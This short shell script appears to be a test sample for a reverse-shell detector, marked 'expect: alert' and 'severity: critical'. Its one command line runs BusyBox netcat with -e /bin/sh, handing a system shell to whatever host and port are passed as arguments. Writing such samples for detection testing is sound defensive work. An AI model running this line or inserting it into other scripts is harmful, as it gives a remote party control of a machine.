#!/bin/sh
# @file busybox-nc-e.sh
# @brief The netcat of BusyBox connects and becomes the shell of the system on the connection.
# @author Santiago Caicedo
#
# source: revshells.com, BusyBox nc -e
# mode: reverse-tcp
# needs: busybox
# expect: alert
# severity: critical

# The shell is given by its path. Given as a bare name, a BusyBox built to prefer its own programs runs the
# shell it carries inside instead, which is what busybox-own-shell measures.
exec busybox nc "$1" "$2" -e /bin/sh
